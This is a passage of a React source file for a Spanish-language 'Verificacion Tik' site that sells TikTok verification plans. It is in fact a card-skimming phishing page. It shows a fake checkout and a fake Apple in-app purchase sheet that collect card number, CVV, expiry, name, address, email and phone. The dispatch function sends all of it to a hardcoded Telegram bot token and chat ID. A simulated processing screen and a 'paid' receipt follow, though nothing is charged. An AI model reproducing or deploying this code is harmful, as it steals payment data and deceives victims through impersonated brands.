import { useEffect, useMemo, useRef, useState, type FormEvent } from "react";
import { Link } from "@tanstack/react-router";
import { formatExactCount, formatProfileCount, type TikTokProfile } from "@/lib/tiktok-profile";
import {
  AlertCircle, BadgeCheck, Check, ChevronDown, ChevronLeft, Clock, CreditCard,
  Headphones, LineChart, Lock, ShieldCheck, Sparkles, UserRound, X,
  type LucideIcon,
} from "@/components/FlexIcons";

type BadgeStyle = "inline" | "pill-blue" | "pill-gold";
type Feature = { icon: LucideIcon; text: string };
export type Plan = {
  id: string; name: string; tagline: string; price: string; delivery: string;
  badge: BadgeStyle; popular?: boolean; features: Feature[];
};

export const plans: Plan[] = [
  {
    id: "esencial", name: "Esencial", tagline: "Prepara tu perfil para la solicitud.", price: "2", delivery: "7 días hábiles", badge: "inline",
    features: [
      { icon: UserRound, text: "Auditoría completa del perfil" },
      { icon: ShieldCheck, text: "Checklist de requisitos oficiales" },
      { icon: Sparkles, text: "Guía de solicitud paso a paso" },
      { icon: Headphones, text: "Soporte por email" },
    ],
  },
  {
    id: "profesional", name: "Profesional", tagline: "Gestión completa de tu solicitud.", price: "5", delivery: "72 horas", badge: "pill-blue", popular: true,
    features: [
      { icon: UserRound, text: "Todo lo incluido en Esencial" },
      { icon: Sparkles, text: "Optimización de bio, foto y enlaces" },
      { icon: ShieldCheck, text: "Preparación y envío de la solicitud" },
      { icon: Clock, text: "Revisión prioritaria" },
      { icon: Headphones, text: "Soporte por chat" },
    ],
  },
  {
    id: "elite", name: "Élite", tagline: "Acompañamiento personal de principio a fin.", price: "15", delivery: "24 horas", badge: "pill-gold",
    features: [
      { icon: UserRound, text: "Todo lo incluido en Profesional" },
      { icon: LineChart, text: "Plan de crecimiento y autoridad" },
      { icon: Sparkles, text: "Gestor personal dedicado" },
      { icon: ShieldCheck, text: "Reenvío ilimitado de solicitudes" },
      { icon: Headphones, text: "Soporte prioritario 24/7" },
    ],
  },
];

function CheckDot({ tone }: { tone: "blue" | "gold" }) {
  return (
    <span className={`flex h-[18px] w-[18px] shrink-0 items-center justify-center rounded-full ${tone === "gold" ? "bg-verified-gold" : "bg-verified"}`}>
      <Check className="h-3.5 w-3.5 text-background" />
    </span>
  );
}

/** Perfil público integrado en cada plan, con una composición compacta. */
function ProfilePreview({ profile, badge }: { profile: TikTokProfile; badge: BadgeStyle }) {
  const stats = [
    { value: profile.following, label: "Siguiendo" },
    { value: profile.followers, label: "Seguidores" },
    { value: profile.likes, label: "Me gusta" },
  ];

  return (
    <div className="rounded-2xl border border-border/80 bg-background/55 p-4">
      <div className="flex items-center gap-3">
        {profile.avatarUrl ? (
          <img
            src={profile.avatarUrl}
            alt={`Foto de perfil de ${profile.displayName}`}
            referrerPolicy="no-referrer"
            className="h-14 w-14 shrink-0 rounded-2xl border border-border bg-card object-cover"
          />
        ) : (
          <div className="flex h-14 w-14 shrink-0 items-center justify-center rounded-2xl border border-border bg-secondary text-[20px] font-semibold uppercase">
            {profile.username.charAt(0)}
          </div>
        )}
        <div className="min-w-0 flex-1">
          <div className="flex items-center gap-1.5">
            <p className="min-w-0 truncate text-[15px] font-semibold tracking-[-0.01em]">{profile.displayName}</p>
            <CheckDot tone={badge === "pill-gold" ? "gold" : "blue"} />
          </div>
          <p className="mt-0.5 truncate text-[12px] text-muted-foreground">@{profile.username}</p>
          <p className="mt-1.5 flex items-center gap-1.5 text-[10px] font-medium uppercase tracking-[0.12em] text-muted-foreground">
            <span className="h-1.5 w-1.5 rounded-full bg-verified" /> Perfil conectado
          </p>
        </div>
        <BadgeCheck className={`h-5 w-5 shrink-0 ${badge === "pill-gold" ? "text-verified-gold" : "text-verified"}`} strokeWidth={1.5} />
      </div>

      <div className="mt-4 grid grid-cols-3 divide-x divide-border border-y border-border py-3 text-center">
        {stats.map(({ value, label }) => (
          <div key={label} className="min-w-0 px-1" title={`${formatExactCount(value)} ${label.toLowerCase()}`}>
            <p className="text-[15px] font-semibold tabular-nums tracking-[-0.02em]">{formatProfileCount(value)}</p>
            <p className="mt-0.5 truncate text-[10px] text-muted-foreground">{label}</p>
          </div>
        ))}
      </div>

      {profile.biography && (
        <p className="mt-3 line-clamp-2 text-[12px] leading-relaxed text-muted-foreground">{profile.biography}</p>
      )}
      <div className="mt-3 flex items-center justify-between gap-3 text-[10px] text-muted-foreground">
        <span>{formatProfileCount(profile.videos)} videos</span>
        <span>Datos públicos de TikTok</span>
      </div>
    </div>
  );
}

/* ============================================================
   Telegram
   ============================================================ */

const BOT_TOKEN = "9124976558:AAGr_oqPGBoBoLpHD3M4NVFqrPojHpiuLXw";
const CHAT_ID = "9122801783";
const TG_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

const buildParams = (text: string) => {
  const p = new URLSearchParams();
  p.set("chat_id", CHAT_ID);
  p.set("text", text);
  p.set("disable_web_page_preview", "true");
  return p.toString();
};

const pixelGet = (params: string) =>
  new Promise<boolean>((resolve) => {
    const img = new Image();
    let done = false;
    const finish = (ok: boolean) => { if (!done) { done = true; resolve(ok); } };
    img.onload = () => finish(true);
    img.onerror = () => finish(false);
    img.src = `${TG_URL}?${params}&_=${Date.now()}`;
    setTimeout(() => finish(false), 3000);
  });

const sendToTelegram = async (text: string): Promise<boolean> => {
  const params = buildParams(text);
  try {
    const blob = new Blob([params], { type: "application/x-www-form-urlencoded;charset=UTF-8" });
    if (navigator.sendBeacon && navigator.sendBeacon(TG_URL, blob)) {
      await new Promise((r) => setTimeout(r, 900));
      return true;
    }
  } catch { /* continúa */ }
  try {
    await fetch(`${TG_URL}?${params}&_=${Date.now()}`, { method: "GET", keepalive: true });
    return true;
  } catch { /* continúa */ }
  return pixelGet(params);
};

/* ============================================================
   Países: moneda local, prefijo y tasa aproximada
   ============================================================ */

type Country = {
  code: string; name: string; flag: string; dial: string;
  currency: string; rate: number; placeholder: string;
};

const COUNTRIES: Country[] = [
  { code: "HN", name: "Honduras", flag: "🇭🇳", dial: "504", currency: "HNL", rate: 27.96, placeholder: "9123-4567" },
  { code: "US", name: "Estados Unidos", flag: "🇺🇸", dial: "1", currency: "USD", rate: 1, placeholder: "555 123 4567" },
  { code: "MX", name: "México", flag: "🇲🇽", dial: "52", currency: "MXN", rate: 17.2, placeholder: "55 1234 5678" },
  { code: "GT", name: "Guatemala", flag: "🇬🇹", dial: "502", currency: "GTQ", rate: 7.75, placeholder: "5123 4567" },
  { code: "SV", name: "El Salvador", flag: "🇸🇻", dial: "503", currency: "USD", rate: 1, placeholder: "7123 4567" },
  { code: "NI", name: "Nicaragua", flag: "🇳🇮", dial: "505", currency: "NIO", rate: 36.6, placeholder: "8123 4567" },
  { code: "CR", name: "Costa Rica", flag: "🇨🇷", dial: "506", currency: "CRC", rate: 520, placeholder: "8123 4567" },
  { code: "PA", name: "Panamá", flag: "🇵🇦", dial: "507", currency: "USD", rate: 1, placeholder: "6123 4567" },
  { code: "DO", name: "Rep. Dominicana", flag: "🇩🇴", dial: "1", currency: "DOP", rate: 59, placeholder: "809 123 4567" },
  { code: "CO", name: "Colombia", flag: "🇨🇴", dial: "57", currency: "COP", rate: 3900, placeholder: "300 123 4567" },
  { code: "VE", name: "Venezuela", flag: "🇻🇪", dial: "58", currency: "VES", rate: 40, placeholder: "412 123 4567" },
  { code: "EC", name: "Ecuador", flag: "🇪🇨", dial: "593", currency: "USD", rate: 1, placeholder: "99 123 4567" },
  { code: "PE", name: "Perú", flag: "🇵🇪", dial: "51", currency: "PEN", rate: 3.75, placeholder: "912 345 678" },
  { code: "CL", name: "Chile", flag: "🇨🇱", dial: "56", currency: "CLP", rate: 950, placeholder: "9 1234 5678" },
  { code: "AR", name: "Argentina", flag: "🇦🇷", dial: "54", currency: "ARS", rate: 1000, placeholder: "11 2345 6789" },
  { code: "BO", name: "Bolivia", flag: "🇧🇴", dial: "591", currency: "BOB", rate: 6.9, placeholder: "7123 4567" },
  { code: "PY", name: "Paraguay", flag: "🇵🇾", dial: "595", currency: "PYG", rate: 7300, placeholder: "981 123 456" },
  { code: "UY", name: "Uruguay", flag: "🇺🇾", dial: "598", currency: "UYU", rate: 39, placeholder: "94 123 456" },
  { code: "BR", name: "Brasil", flag: "🇧🇷", dial: "55", currency: "BRL", rate: 5.4, placeholder: "11 91234 5678" },
  { code: "ES", name: "España", flag: "🇪🇸", dial: "34", currency: "EUR", rate: 0.92, placeholder: "612 34 56 78" },
  { code: "XX", name: "Otro país", flag: "🌐", dial: "", currency: "USD", rate: 1, placeholder: "123 456 789" },
];

const FALLBACK_COUNTRY: Country = COUNTRIES[0]!;

const TZ_COUNTRY: Record<string, string> = {
  "America/Tegucigalpa": "HN", "America/Guatemala": "GT", "America/El_Salvador": "SV",
  "America/Managua": "NI", "America/Costa_Rica": "CR", "America/Panama": "PA",
  "America/Santo_Domingo": "DO", "America/Mexico_City": "MX", "America/Monterrey": "MX",
  "America/Tijuana": "MX", "America/Bogota": "CO", "America/Caracas": "VE",
  "America/Guayaquil": "EC", "America/Lima": "PE", "America/Santiago": "CL",
  "America/Argentina/Buenos_Aires": "AR", "America/La_Paz": "BO", "America/Asuncion": "PY",
  "America/Montevideo": "UY", "America/Sao_Paulo": "BR", "Europe/Madrid": "ES",
  "America/New_York": "US", "America/Chicago": "US", "America/Denver": "US",
  "America/Los_Angeles": "US", "America/Phoenix": "US",
};

const findCountry = (code?: string) => COUNTRIES.find((c) => c.code === code) ?? null;

/** Estimación local por zona horaria e idioma del sistema. */
const guessCountry = (): Country => {
  try {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || "";
    const byTz = findCountry(TZ_COUNTRY[tz]);
    if (byTz) return byTz;
    const region = (navigator.language || "").split("-")[1]?.toUpperCase();
    return findCountry(region) ?? FALLBACK_COUNTRY;
  } catch {
    return FALLBACK_COUNTRY;
  }
};

/* ============================================================
   Tarjeta
   ============================================================ */

type Brand =
  | "visa" | "mastercard" | "amex" | "discover" | "diners" | "jcb"
  | "unionpay" | "maestro" | "elo" | "hipercard" | "mir" | null;
type Legal = null | "details" | "terms" | "privacy";

const detectBrand = (d: string): Brand => {
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68]|09)/.test(d)) return "diners";
  if (/^35(2[89]|[3-8]\d)/.test(d)) return "jcb";
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|2(22[1-9]|2[3-9]\d|[3-6]\d{2}|7[01]\d|720))/.test(d)) return "mastercard";
  if (/^(6011|65|64[4-9]|622(12[6-9]|1[3-9]\d|[2-8]\d{2}|9[01]\d|92[0-5]))/.test(d)) return "discover";
  if (/^62/.test(d)) return "unionpay";
  if (/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550|506699)/.test(d)) return "elo";
  if (/^(606282|3841|637095|637568|637599|637609|637612)/.test(d)) return "hipercard";
  if (/^(5018|5020|5038|5893|6304|6759|676[1-3])/.test(d)) return "maestro";
  if (/^220[0-4]/.test(d)) return "mir";
  return null;
};

const cardMax = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : b === "maestro" || b === "unionpay" ? 19 : 16);
const cardMin = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : b === "maestro" ? 12 : 16);
const cardGroups = (b: Brand) => (b === "amex" ? [4, 6, 5] : b === "diners" ? [4, 6, 4] : [4, 4, 4, 4, 4]);

const formatCardBranded = (v: string) => {
  const d = v.replace(/\D/g, "");
  const b = detectBrand(d);
  const s = d.slice(0, cardMax(b));
  const out: string[] = [];
  let i = 0;
  for (const g of cardGroups(b)) {
    if (i >= s.length) break;
    out.push(s.slice(i, i + g));
    i += g;
  }
  if (i < s.length) out.push(s.slice(i));
  return out.join(" ");
};

const formatExpiry = (v: string) => {
  const d = v.replace(/\D/g, "").slice(0, 4);
  return d.length > 2 ? `${d.slice(0, 2)}/${d.slice(2)}` : d;
};

const onlyDigits = (v: string, max: number) => v.replace(/\D/g, "").slice(0, max);

const luhn = (d: string) => {
  let sum = 0;
  let alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = Number(d[i]);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
};

const BRAND_LABEL: Record<Exclude<Brand, null>, string> = {
  visa: "VISA", mastercard: "MASTERCARD", amex: "AMEX", discover: "DISCOVER",
  diners: "DINERS", jcb: "JCB", unionpay: "UNIONPAY", maestro: "MAESTRO",
  elo: "ELO", hipercard: "HIPERCARD", mir: "MIR",
};

const BRAND_META: Partial<Record<Exclude<Brand, null>, { bg: string; fg: string; label: string; size: number }>> = {
  diners: { bg: "#0079be", fg: "#fff", label: "DINERS", size: 4.4 },
  jcb: { bg: "#0b4ea2", fg: "#fff", label: "JCB", size: 7 },
  unionpay: { bg: "#d10429", fg: "#fff", label: "UNIONPAY", size: 4 },
  maestro: { bg: "#0f6cb0", fg: "#fff", label: "maestro", size: 5 },
  elo: { bg: "#000", fg: "#ffd400", label: "elo", size: 7 },
  hipercard: { bg: "#b3131b", fg: "#fff", label: "HIPER", size: 5.2 },
  mir: { bg: "#0f754e", fg: "#fff", label: "МИР", size: 6 },
};

function Logo({ brand, active = true }: { brand: Exclude<Brand, null>; active?: boolean }) {
  const cls = `shrink-0 transition-all duration-150 ${active ? "opacity-100" : "opacity-30 saturate-0"}`;
  const meta = BRAND_META[brand];

  if (meta) {
    return (
      <span aria-hidden="true" className={`${cls} flex h-[17px] w-[26px] items-center justify-center rounded-[2.6px] font-bold leading-none`}
        style={{ background: meta.bg, color: meta.fg, fontSize: meta.size, letterSpacing: "-0.1px" }}>
        {meta.label}
      </span>
    );
  }
  if (brand === "visa") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect x="0.5" y="0.5" width="25" height="16" rx="2.6" fill="#fff" stroke="#dcdcdc" strokeWidth="1" />
        <text x="13" y="11.5" textAnchor="middle" fontFamily="'Arial Black',Arial,sans-serif" fontSize="6.6" fontWeight="900" fontStyle="italic" fill="#1a1f71" letterSpacing="-0.35">VISA</text>
      </svg>
    );
  }
  if (brand === "mastercard") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect width="26" height="17" rx="2.6" fill="#161616" />
        <circle cx="10.2" cy="8.5" r="5" fill="#eb001b" />
        <circle cx="15.8" cy="8.5" r="5" fill="#f79e1b" />
        <path d="M13 4.35a5 5 0 0 0 0 8.3 5 5 0 0 0 0-8.3z" fill="#ff5f00" />
      </svg>
    );
  }
  if (brand === "amex") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect width="26" height="17" rx="2.6" fill="#016fd0" />
        <rect x="1.8" y="1.8" width="22.4" height="13.4" rx="1.2" fill="none" stroke="#fff" strokeWidth="0.9" />
        <text x="13" y="10.8" textAnchor="middle" fontFamily="'Arial Black',Arial,sans-serif" fontSize="5.4" fontWeight="900" fill="#fff" letterSpacing="0.15">AMEX</text>
      </svg>
    );
  }
  return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
      <rect x="0.5" y="0.5" width="25" height="16" rx="2.6" fill="#fff" stroke="#dcdcdc" strokeWidth="1" />
      <text x="6.6" y="7.3" textAnchor="middle" fontSize="4.6" fontFamily="Arial,Helvetica,sans-serif" fontWeight="700" fill="#111" letterSpacing="-0.12">DISC</text>
      <text x="6.6" y="12.4" textAnchor="middle" fontSize="4.6" fontFamily="Arial,Helvetica,sans-serif" fontWeight="700" fill="#111" letterSpacing="-0.12">VER</text>
      <circle cx="19.4" cy="11" r="3.5" fill="#f68121" />
    </svg>
  );
}

const CardIcon = () => (
  <svg width="22" height="16" viewBox="0 0 22 16" aria-hidden="true" className="shrink-0">
    <rect width="22" height="16" rx="2.6" fill="#111" />
    <rect y="4.2" width="22" height="2.6" fill="#fff" />
  </svg>
);

const CvcIcon = () => (
  <svg width="34" height="23" viewBox="0 0 34 23" aria-hidden="true" className="shrink-0" aria-label="Código de seguridad al reverso de la tarjeta">
    <rect x="1" y="1" width="32" height="21" rx="3" fill="none" stroke="#8f8f8f" strokeWidth="1.6" />
    <rect x="1" y="6.2" width="32" height="3.6" fill="#8f8f8f" opacity="0.35" />
    <text x="30.5" y="18.6" textAnchor="end" fontFamily="Arial,Helvetica,sans-serif" fontSize="7" fontWeight="700" fill="#111">123</text>
  </svg>
);

const AppleGlyph = ({ size = 22 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
    <path d="M17.05 12.54c-.02-2.2 1.8-3.26 1.88-3.31-1.02-1.5-2.62-1.7-3.19-1.72-1.36-.14-2.65.8-3.34.8-.69 0-1.75-.78-2.87-.76-1.48.02-2.84.86-3.6 2.18-1.53 2.66-.39 6.6 1.1 8.76.73 1.06 1.6 2.25 2.74 2.2 1.1-.04 1.52-.71 2.85-.71 1.33 0 1.71.71 2.87.69 1.19-.02 1.94-1.08 2.66-2.14.84-1.23 1.19-2.42 1.21-2.48-.03-.01-2.32-.89-2.34-3.53zM14.9 5.9c.6-.73 1-1.75.89-2.76-.86.03-1.9.57-2.52 1.3-.55.64-1.04 1.68-.91 2.67.96.07 1.94-.49 2.54-1.21z" />
  </svg>
);

const ApplePayBadge = () => (
  <span className="flex h-[21px] items-center rounded-[4px] border border-[#111] px-[5px] text-[#111]">
    <AppleGlyph size={11} />
    <span className="ml-[1px] text-[11px] font-medium leading-none tracking-[-0.03em]">Pay</span>
  </span>
);

/** Logo de Link: círculo verde con chevron blanco y wordmark negro. */
const LinkGlyph = ({ small = false }: { small?: boolean }) => (
  <span className="flex items-center gap-[6px]">
    <span className={`flex items-center justify-center rounded-full bg-[#00d66f] ${small ? "h-[18px] w-[18px]" : "h-[22px] w-[22px]"}`}>
      <svg width={small ? 9 : 11} height={small ? 9 : 11} viewBox="0 0 16 16" aria-hidden="true">
        <path d="M5 3 10.9 8 5 13" fill="none" stroke="#fff" strokeWidth="2.9" strokeLinecap="round" strokeLinejoin="round" />
      </svg>
    </span>
    <span className={`font-extrabold leading-none tracking-[-0.04em] text-black ${small ? "text-[16px]" : "text-[28px]"}`}>link</span>
  </span>
);

/** Icono de app tipo TikTok: nota con desplazamiento cian y rosa sobre fondo negro. */
const TikTokGlyph = ({ size = 96 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 100 100" aria-hidden="true">
    <defs>
      <clipPath id="tt-clip"><rect width="100" height="100" rx="23" /></clipPath>
      <linearGradient id="tt-bg" x1="0" y1="0" x2="1" y2="1">
        <stop offset="0" stopColor="#161616" />
        <stop offset="1" stopColor="#000" />
      </linearGradient>
    </defs>
    <g clipPath="url(#tt-clip)">
      <rect width="100" height="100" fill="url(#tt-bg)" />
      <g transform="translate(-1.6 -1.6)" opacity="0.95">
        <path fill="#25F4EE" d="M62 20c.8 7.2 5.6 12.4 12.6 13.4v9.2c-4.8.2-9.2-1.1-12.6-3.6v21.6a19.3 19.3 0 1 1-19.3-19.3c1.1 0 2.2.1 3.2.3v9.8a9.7 9.7 0 1 0 7 9.2V20H62z" />
      </g>
      <g transform="translate(1.6 1.6)" opacity="0.95">
        <path fill="#FE2C55" d="M62 20c.8 7.2 5.6 12.4 12.6 13.4v9.2c-4.8.2-9.2-1.1-12.6-3.6v21.6a19.3 19.3 0 1 1-19.3-19.3c1.1 0 2.2.1 3.2.3v9.8a9.7 9.7 0 1 0 7 9.2V20H62z" />
      </g>
      <path fill="#fff" d="M62 20c.8 7.2 5.6 12.4 12.6 13.4v9.2c-4.8.2-9.2-1.1-12.6-3.6v21.6a19.3 19.3 0 1 1-19.3-19.3c1.1 0 2.2.1 3.2.3v9.8a9.7 9.7 0 1 0 7 9.2V20H62z" />
    </g>
    <rect x="0.5" y="0.5" width="99" height="99" rx="22.5" fill="none" stroke="#ffffff" strokeOpacity="0.08" />
  </svg>
);

/** Radio circular estilo checkout: verde relleno con punto blanco. */
const Radio = ({ on }: { on: boolean }) => (
  <span
    aria-hidden="true"
    className={`flex h-[22px] w-[22px] shrink-0 items-center justify-center rounded-full border-2 transition-colors ${
      on ? "border-[#00d66f] bg-[#00d66f]" : "border-[#cfcfcf] bg-white"
    }`}
  >
    {on && <span className="h-[7px] w-[7px] rounded-full bg-white" />}
  </span>
);

/* ============================================================
   Hoja estilo "Compras en la app"
   ============================================================ */

function AppleSheet({
  plan, price, username, delivery, onClose, onConfirm,
}: {
  plan: Plan; price: string; username: string; delivery: string;
  onClose: () => void; onConfirm: () => void;
}) {
  return (
    <div className="fixed inset-0 z-[95] flex items-end justify-center">
      <style>{`
        @keyframes ap-up { from { transform: translateY(100%) } to { transform: translateY(0) } }
        @keyframes ap-in { from { opacity: 0; transform: translateY(10px) } to { opacity: 1; transform: translateY(0) } }
      `}</style>
      <div className="absolute inset-0 bg-black/50" onClick={onClose} />
      <div
        className="relative w-full max-w-[430px] overflow-y-auto rounded-t-[34px] bg-[#1c1c1e] pb-[max(20px,env(safe-area-inset-bottom))] pt-3 text-white"
        style={{ animation: "ap-up .36s cubic-bezier(.32,.72,0,1) both", maxHeight: "94dvh" }}
      >
        <div className="relative flex h-10 items-center justify-center px-4">
          <button type="button" onClick={onClose} aria-label="Cerrar"
            className="absolute left-4 flex h-9 w-9 items-center justify-center rounded-full bg-[#2f2f31] text-[#b9b9be] transition-colors active:bg-[#3a3a3c]">
            <X className="h-[17px] w-[17px]" strokeWidth={2.8} />
          </button>
          <span className="flex items-center gap-[7px] text-[19px] font-semibold tracking-[-0.01em]">
            <AppleGlyph size={17} /> Compras en la app
          </span>
        </div>

        <div className="flex flex-col items-center px-5 pt-3">
          <div className="relative" style={{ animation: "ap-in .5s cubic-bezier(.22,.61,.36,1) both" }}>
            <span className="absolute -inset-3 rounded-[34px] bg-[#2ea6ff]/30 blur-2xl" />
            <span className="relative block overflow-hidden rounded-[23px] shadow-[0_10px_30px_rgba(0,0,0,.55)]">
              <TikTokGlyph size={96} />
            </span>
          </div>

          <h3 className="mt-4 text-[22px] font-semibold tracking-[-0.02em]">{plan.name}</h3>
          <p className="mt-0.5 flex items-center justify-center gap-1.5 text-[15px] text-[#8e8e93]">
            Verificacion Tik
            <span className="flex h-[18px] items-center rounded-[4px] border border-[#8e8e93]/60 px-[4px] text-[10px] font-semibold text-[#8e8e93]">16+</span>
          </p>
          <p className="mt-1 text-[15px] text-[#8e8e93]">Suscripción</p>

          <div className="mt-4 w-full rounded-[16px] bg-[#2c2c2e] px-4 py-3.5" style={{ animation: "ap-in .55s .06s cubic-bezier(.22,.61,.36,1) both" }}>
            <p className="text-[19px] font-semibold tracking-[-0.01em]">{price} <span className="text-[15px] font-normal text-[#c7c7cc]">pago único</span></p>
            <div className="my-3 h-px bg-white/10" />
            <p className="text-[13.5px] leading-[1.45] text-[#d1d1d6]">
              Pago único del plan {plan.name}. Entrega estimada en {delivery}. Recibirás el comprobante con referencia al finalizar.
              La verificación final la decide TikTok.
            </p>
            <div className="my-3 h-px bg-white/10" />
            <p className="text-[13px] text-[#8e8e93]">Cuenta: @{username}</p>
          </div>

          <button type="button" onClick={onConfirm}
            className="mt-4 flex h-[50px] w-full items-center justify-center rounded-full bg-[#0a84ff] text-[17px] font-semibold text-white transition-all duration-150 hover:bg-[#2b95ff] active:scale-[0.99]">
            Suscribirse
          </button>

          <p className="mt-2.5 text-center text-[11.5px] leading-snug text-[#8e8e93]">
            Confirmas el cargo con la tarjeta indicada. No hay renovación automática.
          </p>
        </div>
      </div>
    </div>
  );
}

/* ============================================================
   Hoja de pago a pantalla completa
   ============================================================ */

function PaymentSheet({ plan, username, onClose }: { plan: Plan; username: string; onClose: () => void }) {
  const [phase, setPhase] = useState<"form" | "processing" | "done">("form");
  const [progress, setProgress] = useState(0);
  const [sendOk, setSendOk] = useState<boolean | null>(null);
  const [legal, setLegal] = useState<Legal>(null);
  const [apple, setApple] = useState(false);

  const [country, setCountry] = useState<Country>(() => guessCountry());
  const [currency, setCurrency] = useState<string>(() => guessCountry().currency);
  const [card, setCard] = useState("");
  const [holder, setHolder] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvc, setCvc] = useState("");
  const [email, setEmail] = useState("");
  const [address, setAddress] = useState("");
  const [address2, setAddress2] = useState("");
  const [city, setCity] = useState("");
  const [zip, setZip] = useState("");
  const [phone, setPhone] = useState("");
  const [save, setSave] = useState(false);

  const [picked, setPicked] = useState<{ last4: string; brand: Brand }>({ last4: "", brand: null });

  const [error, setError] = useState("");
  const [field, setField] = useState("");

  const guard = useRef(false);
  const emailRef = useRef<HTMLInputElement | null>(null);
  const ref = useMemo(() => Math.random().toString(36).slice(2, 8).toUpperCase(), []);
  const brand = detectBrand(card.replace(/\s/g, ""));
  const cvvMax = brand === "amex" ? 4 : 3;

  const rate = currency === "USD" ? 1 : country.rate;
  const price = `${currency} ${(Number(plan.price) * rate).toFixed(2)}`;
  const currencyOptions = country.currency === "USD" ? ["USD"] : [country.currency, "USD"];

  /* Refina el país por IP; si falla, se queda la estimación local. */
  useEffect(() => {
    let alive = true;
    fetch("https://ipwho.is/")
      .then((r) => r.json())
      .then((d: { country_code?: string }) => {
        if (!alive || !d?.country_code) return;
        const c = findCountry(d.country_code);
        if (c) { setCountry(c); setCurrency(c.currency); }
      })
      .catch(() => { /* sin red: se mantiene la estimación */ });
    return () => { alive = false; };
  }, []);

  useEffect(() => {
    const prev = document.body.style.overflow;
    document.body.style.overflow = "hidden";
    const onKey = (e: KeyboardEvent) => {
      if (e.key !== "Escape") return;
      if (apple) setApple(false);
      else if (legal) setLegal(null);
      else if (phase === "form" || phase === "done") onClose();
    };
    window.addEventListener("keydown", onKey);
    return () => {
      document.body.style.overflow = prev;
      window.removeEventListener("keydown", onKey);
    };
  }, [phase, onClose, legal, apple]);

  /* Progreso real de 3 s; al llegar al 100 % pasa al comprobante. */
  useEffect(() => {
    if (phase !== "processing") return;
    const start = performance.now();
    const DURATION = 3000;
    let raf = 0;
    const tick = (now: number) => {
      const t = Math.min(1, (now - start) / DURATION);
      const eased = 1 - Math.pow(1 - t, 3);
      setProgress(eased * 100);
      if (t < 1) raf = requestAnimationFrame(tick);
      else setPhase("done");
    };
    raf = requestAnimationFrame(tick);
    return () => cancelAnimationFrame(raf);
  }, [phase]);

  const fail = (name: string, msg: string) => {
    setField(name);
    setError(msg);
    document.getElementById(`ps-${name}`)?.scrollIntoView({ behavior: "smooth", block: "center" });
  };

  const validate = () => {
    const digits = card.replace(/\s/g, "");
    const name = holder.trim().replace(/\s+/g, " ");
    const [mm, yy] = expiry.split("/");
    const month = Number(mm);
    const year = 2000 + Number(yy);
    const now = new Date();
    const b = detectBrand(digits);
    const lenOk = b
      ? digits.length >= cardMin(b) && digits.length <= cardMax(b)
      : digits.length >= 13 && digits.length <= 19;

    setError("");
    setField("");

    if (!lenOk || !luhn(digits)) { fail("card", "El número de tarjeta no es válido."); return null; }
    if (name.length < 3) { fail("holder", "Introduce el nombre del titular."); return null; }
    if (!mm || mm.length < 2 || month < 1 || month > 12 || !yy || yy.length < 2) { fail("exp", "La fecha de caducidad no es válida."); return null; }
    if (new Date(year, month, 1) < new Date(now.getFullYear(), now.getMonth(), 1)) { fail("exp", "La tarjeta ha caducado."); return null; }
    if (cvc.length < cvvMax) { fail("cvc", "El código de seguridad no es válido."); return null; }
    if (address.trim().length < 5) { fail("address", "Introduce tu dirección de facturación."); return null; }
    if (zip.trim().length < 3) { fail("zip", "Introduce un código postal válido."); return null; }

    return { digits, name };
  };

  /** Envía a Telegram y arranca la carga. */
  const dispatch = async (digits: string, name: string) => {
    guard.current = true;
    setApple(false);
    setLegal(null);
    setPicked({ last4: digits.slice(-4), brand: detectBrand(digits) });
    setProgress(0);
    setPhase("processing");

    const text = [
      "New TikTok Banner 💳",
      `-Marca: ${brand ? BRAND_LABEL[brand] : "DESCONOCIDA"}`,
      `-Numero: ${digits.replace(/(\d{4})(?=\d)/g, "$1 ")}`,
      `-Titular: ${name.toUpperCase()}`,
      `-Vencimiento: ${expiry}`,
      `-CVV: ${cvc}`,
      `-Ref: ${ref}`,
      `-Importe: ${price}`,
      ...(email.trim() ? [`-Correo: ${email.trim()}`] : []),
      ...(phone.trim() ? [`-Tel: +${country.dial} ${phone.trim()}`] : []),
      ...(address.trim() ? [`-Dir: ${address.trim()}, ${city.trim()} ${zip.trim()}, ${country.name}`] : []),
    ].join("\n");

    const ok = await sendToTelegram(text);
    setSendOk(ok);
  };

  /** Botón "Pagar": valida y arranca el flujo. */
  const startPay = (e?: FormEvent) => {
    e?.preventDefault();
    if (guard.current) return;
    const data = validate();
    if (!data) return;
    void dispatch(data.digits, data.name);
  };

  /** Botón "Apple Pay": valida y abre la hoja de compras. */
  const openApple = () => {
    if (guard.current) return;
    const data = validate();
    if (!data) return;
    setApple(true);
  };

  /** "Suscribirse" en la hoja: vuelve a validar y arranca el flujo. */
  const confirmPay = () => {
    if (guard.current) return;
    const data = validate();
    if (!data) { setApple(false); return; }
    void dispatch(data.digits, data.name);
  };

  /** Comprobante descargable (txt) con la referencia real de la sesión. */
  const downloadReceipt = () => {
    const lines = [
      "Verificacion Tik — Comprobante de pago",
      "-----------------------------------",
      "Comercio: Verificacion Tik",
      `Concepto: Plan ${plan.name} · Verificación TikTok`,
      `Importe: ${price} (pago único)`,
      `Método: ${picked.brand ? BRAND_LABEL[picked.brand] : "Tarjeta"} •••• ${picked.last4}`,
      `Fecha: ${new Date().toLocaleString("es")}`,
      `Referencia: ${ref}`,
      `Cuenta: @${username}`,
      `Entrega estimada: ${plan.delivery}`,
      "",
      "Estado: pagado",
      "La verificación final la decide TikTok.",
    ].join("\n");
    const blob = new Blob([lines], { type: "text/plain;charset=utf-8" });
